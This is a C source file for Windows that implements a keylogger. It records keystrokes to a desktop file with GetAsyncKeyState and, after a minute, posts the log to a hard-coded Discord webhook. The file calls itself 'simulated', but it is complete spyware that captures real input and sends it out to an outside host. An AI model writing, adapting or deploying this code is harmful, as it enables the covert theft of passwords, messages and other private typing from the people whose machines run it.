#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <curl/curl.h>
#include <windows.h>

#define WEBHOOK_URL "https://discord.com/api/webhooks/1502900117861171211/auyin9JO8ui5SnLrqwYLm1P3DCGDDXVwdJpKkxBUFrRUiUmQBSLtsyiFSY0X33lG4KS9"
#define LOG_FILE_PATH "C:\\Users\\YourName\\Desktop\\keylog.txt"

char *read_file(const char *path) {
    FILE *file = fopen(path, "rb");
    if (!file) {
        perror("Failed to open file");
        return NULL;
    }

    fseek(file, 0, SEEK_END);
    long size = ftell(file);
    rewind(file);

    char *buffer = malloc(size + 1);
    if (!buffer) {
        fclose(file);
        return NULL;
    }

    fread(buffer, 1, size, file);
    buffer[size] = '\0';

    fclose(file);
    return buffer;
}

int send_to_discord(const char *message) {
    CURL *curl;
    CURLcode res;

    curl_global_init(CURL_GLOBAL_DEFAULT);
    curl = curl_easy_init();

    if (!curl) {
        return 1;
    }

    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");

    char *escaped = curl_easy_escape(curl, message, 0);

    char payload[6000];
    snprintf(payload, sizeof(payload),
        "{\"content\":\"```%s```\"}",
        escaped
    );

    curl_easy_setopt(curl, CURLOPT_URL, WEBHOOK_URL);
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, payload);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);

    res = curl_easy_perform(curl);

    curl_free(escaped);
    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    curl_global_cleanup();

    return res != CURLE_OK;
}

void log_keystrokes() {
    FILE *log_file;
    char key;

    // Open or create the log file in append mode
    log_file = fopen(LOG_FILE_PATH, "a");

    if (log_file == NULL) {
        printf("Failed to open log file.\n");
        return;
    }

    while (1) {
        Sleep(10); // Reduce CPU usage

        for (key = 8; key <= 222; key++) {
            if (GetAsyncKeyState(key) & 1) {
                fprintf(log_file, "%c", key);
            }
        }
    }

    fclose(log_file);
}

int main() {
    printf("Simulated Keylogger started. Logging keystrokes to %s\n", LOG_FILE_PATH);

    // Start logging keystrokes in a separate thread
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)log_keystrokes, NULL, 0, NULL);
    if (hThread == NULL) {
        printf("Failed to create thread.\n");
        return 1;
    }

    // Wait for some time to allow the keylogger to capture keystrokes
    Sleep(60000); // Wait for 60 seconds

    // Read the logged keystrokes from the file
    char *contents = read_file(LOG_FILE_PATH);

    if (!contents) {
        printf("Could not read log file.\n");
        return 1;
    }

    // Send the contents to Discord
    if (send_to_discord(contents) == 0) {
        printf("Sent to Discord successfully.\n");
    } else {
        printf("Failed to send to Discord.\n");
    }

    free(contents);

    // Clean up and exit
    CloseHandle(hThread);
    return 0;
}
